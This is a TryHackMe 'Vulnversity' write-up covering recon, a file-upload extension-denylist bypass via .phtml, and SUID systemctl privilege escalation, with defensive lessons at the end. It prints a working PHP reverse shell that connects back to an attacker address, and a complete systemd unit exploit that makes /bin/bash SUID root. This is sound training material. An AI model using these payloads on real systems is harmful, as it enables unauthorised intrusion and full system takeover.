# Vulnversity — TryHackMe

| Field | Value |
|---|---|
| Platform | TryHackMe |
| Difficulty | Easy |
| Category | Web → Linux PE |
| Date solved | 2024-06-15 |
| Time spent | ~1h |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

Vulnversity was the warm-up I picked the week before the KPI internal CTF. I needed to practise file-upload bypass tricks, because a small bird (the CTF organisers) had hinted there'd be at least one upload challenge in the network-defender track and I wanted to be sure I could spot the usual filter mistakes.

Two things I expected to learn:
1. MIME-type vs extension filtering — which forms of "is this a safe file?" check actually work and which are easy to bypass.
2. Linux SUID privilege escalation against a binary that has known PE primitives. The obvious candidate from GTFOBins was going to be the answer; I just needed to identify which one was on the box.

## Recon

```bash
sudo nmap -p- -sC -sV -oN nmap-vv $IP
```

```
21/tcp   open  ftp     vsftpd 3.0.3
22/tcp   open  ssh     OpenSSH 7.2p2
139/tcp  open  netbios-ssn Samba smbd 4.x
445/tcp  open  netbios-ssn Samba smbd 4.x
3128/tcp open  http-proxy Squid http proxy 3.5.12
3333/tcp open  http    Apache httpd 2.4.18
```

Six ports — wider than usual for an easy room. The interesting one is 3333: an Apache instance hosting a "Vulnversity" themed faux-academic site. Browsing port 3333 shows a multi-page site with a `/internal/` route hidden behind a 404; everything else is static.

Run a directory fuzzer:

```bash
gobuster dir -u http://$IP:3333/ -w /usr/share/wordlists/dirb/common.txt
```

```
/internal/    (Status: 200) [Size: 1126]
```

OK so `/internal/` exists but isn't linked from the main site. Browse to it: an upload form that says "upload a PHP file for testing".

## Foothold — file upload bypass

A short conceptual aside on file-upload filtering, since this is the meat of the box:

- **Extension allowlist** — the server checks the filename extension (`.jpg`, `.png`, `.gif`) and rejects anything else. Strong if implemented strictly. Weakened by case-insensitivity bugs (`.PHP` vs `.php`), null-byte truncation (older PHP), or extension-confusion (`.php.jpg` parsed as PHP if Apache's MIME mapping is loose).
- **Extension denylist** — server rejects `.php`, `.phtml`, etc. **Useless in practice** because PHP has many filename suffixes that Apache's `mod_php` will execute by default: `.php3`, `.php4`, `.php5`, `.phtml`, `.phps` (and on misconfigured servers, even more exotic ones).
- **MIME-type check** — server reads the `Content-Type` header from the upload request. **Always trivially bypassable** because the client controls the header. Set `Content-Type: image/jpeg` on a PHP payload upload and most servers happily accept.
- **Magic-byte check** — server reads the first N bytes of the uploaded file content and verifies they match the expected file format's signature. Stronger than header check, but bypassable by appending PHP after a real image's magic bytes (most parsers stop at the JPEG end-marker; PHP after that still gets executed).
- **Re-encoding** (the only really strong defence) — server reads the file as an image, decodes it, re-encodes it to its own format. Any non-image bytes in the original are discarded. Compute-expensive but actually safe.

Quick test of which filter Vulnversity uses:

Upload `shell.php` directly — rejected. Upload `shell.jpg` (a PHP file with a `.jpg` extension) — accepted, but Apache won't execute it as PHP.

The path is the **extension-denylist with incomplete coverage**: try alternative PHP extensions.

`shell.phtml`:

```bash
curl -F "files=@shell.phtml" http://$IP:3333/internal/upload.php
# Response: "shell.phtml has been uploaded"
```

Accepted. Now access it:

```
http://$IP:3333/internal/uploads/shell.phtml
```

`shell.phtml` is a pentestmonkey-style PHP reverse shell:

```php
<?php
$sock = fsockopen("10.10.X.X", 4444);
$proc = proc_open("/bin/sh -i", array(0=>$sock,1=>$sock,2=>$sock), $pipes);
?>
```

Listener on attacker side caught:

```
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

User flag in `/home/bill/user.txt`.

## Privilege escalation — SUID systemctl

`find / -perm -4000 -type f 2>/dev/null` enumeration:

```
/bin/su
/bin/mount
/bin/umount
/bin/ping
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/chfn
/bin/systemctl     <-- this one is unusual
```

`/bin/systemctl` with the SUID bit set is a misconfiguration — systemctl is **not** SUID-bit-set in any normal Debian/Ubuntu install. This is the intended PE.

Conceptually, the trick is: SUID-systemctl lets us write a `.service` unit and run it via `systemctl daemon-reload` + `systemctl start <our-unit>`. The unit file's `ExecStart` will run as root because systemd executes services as root by default.

Build a unit that gives us root:

```bash
TF=$(mktemp).service
cat > $TF <<'EOF'
[Unit]
Description=opsec
[Service]
Type=oneshot
ExecStart=/bin/sh -c "chmod +s /bin/bash"
[Install]
WantedBy=multi-user.target
EOF

/bin/systemctl link $TF
/bin/systemctl enable --now $(basename $TF)
```

After it runs, `/bin/bash` has the SUID bit set:

```
$ ls -la /bin/bash
-rwsr-xr-x 1 root root 1029624 ... /bin/bash

$ /bin/bash -p
bash-4.4# id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
bash-4.4# cat /root/root.txt
<flag>
```

`bash -p` again — without `-p`, bash drops effective UID. Same trap as Cap.

## What I learned

**1. SUID binaries that aren't supposed to be SUID are the highest-confidence PE indicator.** I added a one-liner to my linux-ir-cheatsheet for IR triage:

```bash
# diff the box's SUID set against a known-good Debian SUID list
find / -perm -4000 -type f 2>/dev/null > /tmp/now.txt
comm -23 <(sort /tmp/now.txt) <(sort /usr/share/baseline-suid-debian-12.txt)
```

For SOC use, an `auditd` rule on `chmod +s` system calls catches the bit being set in real-time:

```
-a always,exit -F arch=b64 -S chmod -S fchmod -S fchmodat -F a1&04000 -k suid_set
```

**2. File-upload filter bypasses are still everywhere in 2024.** Specifically, **extension denylists are the wrong design** — there are too many PHP-executing extensions (`.php`, `.phtml`, `.php3`, `.php4`, `.php5`, `.phps`, `.pht`, `.phar`) and Apache's `mod_php` config can include arbitrary ones. The only safe form of upload filtering is a strict allowlist (e.g. exactly `.jpg`/`.jpeg`/`.png`) plus magic-byte verification plus re-encoding through an image library. For client-facing audit work at Brights, I now flag any `<form enctype="multipart/form-data">` whose server-side handler I haven't seen the source of.

## Things I tried that didn't work

- **Started with MIME-type bypass** — uploaded a `.php` file with `Content-Type: image/jpeg`. The server explicitly checks the extension after the upload, not the MIME, so changing the header didn't help. Lesson: identify which filter the target uses before throwing payloads at it.
- **Tried `.php.jpg`** — Apache's MIME config on this box was strict and didn't multi-parse extensions. Modern Apache rarely does the loose extension-chaining the way some old Apache 1.3 configs did.
- **Forgot `bash -p`** on first PE attempt and got dropped back to www-data — same mistake as Cap. Calibrating: when you've just escalated via SUID, always use `-p` on bash and check `id` immediately.

## References

- GTFOBins SUID exploit pages for systemctl: <https://gtfobins.github.io/gtfobins/systemctl/>.
- SecLists has a comprehensive PHP-extension-bypass wordlist for upload-filter testing.
- Apache `mod_php` config notes: which extensions are mapped depends on `AddHandler` and `AddType` directives in the vhost; default behaviour is conservative but admin custom configs widen the surface.

Solid easy room with two distinct lessons on the same box. Good for first-time-CTF practice.
